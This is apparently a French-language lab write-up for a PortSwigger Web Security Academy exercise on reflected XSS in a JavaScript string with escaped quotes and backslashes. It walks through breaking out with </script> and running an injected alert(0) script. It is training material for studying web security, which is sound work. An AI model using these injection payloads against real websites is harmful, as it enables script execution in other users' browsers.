---
icon: code
---

# XSS dans une chaîne JavaScript avec apostrophe et antislash échappés

### Reflected XSS into a JavaScript string with single quote and backslash escaped

{% embed url="https://portswigger.net/web-security/cross-site-scripting/contexts/lab-javascript-string-single-quote-backslash-escaped" %}

Reflected XSS dans la fonctionnalité de suivi des termes de recherche. La valeur reflétée est insérée dans une chaîne JavaScript ; les apostrophes simples et les backslashes sont échappés, ce qui complique l’évasion.

Objectif

* Réussir à sortir de la chaîne JavaScript échappée et appeler la fonction `alert()`.

<figure><img src="../../.gitbook/assets/{B4BF6BF3-E865-4CA6-93C3-77F303A56C58}.png" alt=""><figcaption></figcaption></figure>

Observations actuelles

* Si on envoie `testing`, la valeur est stockée dans la variable `searchTerm` du script.
* Tentative d’introduire une nouvelle variable :\
  `testing'; var=test='thisIsATest`\
  → on observe que des guillemets et des antislashs () sont injectés/présents et empêchent l’injection directe.

```bash
testing'; var=test='thisIsATest
```

* En insérant simplement la balise de fermeture de script, on peut fermer le contexte script : `</script>`

```javascript
</script>
```

<figure><img src="../../.gitbook/assets/{4896DDCD-7438-4CDB-8BCD-A2182B9B0377}.png" alt=""><figcaption></figcaption></figure>

* Après fermeture, du texte HTML simple peut être rendu : `</script><h1>HACK</h1>`

```javascript
</script><h1>HACK</h1>
```

<figure><img src="../../.gitbook/assets/{48AD1C5D-80B0-4D32-97C0-65A58F29B55B}.png" alt=""><figcaption></figcaption></figure>

* Et enfin, il est possible d’exécuter un `alert` en ajoutant un nouveau `<script>` après la fermeture : `</script><script>alert(0)</script>`

```javascript
</script><script>alert(0)</script>
```

<figure><img src="../../.gitbook/assets/{C137BE47-B233-47C6-9F68-398E189107DF}.png" alt=""><figcaption></figcaption></figure>
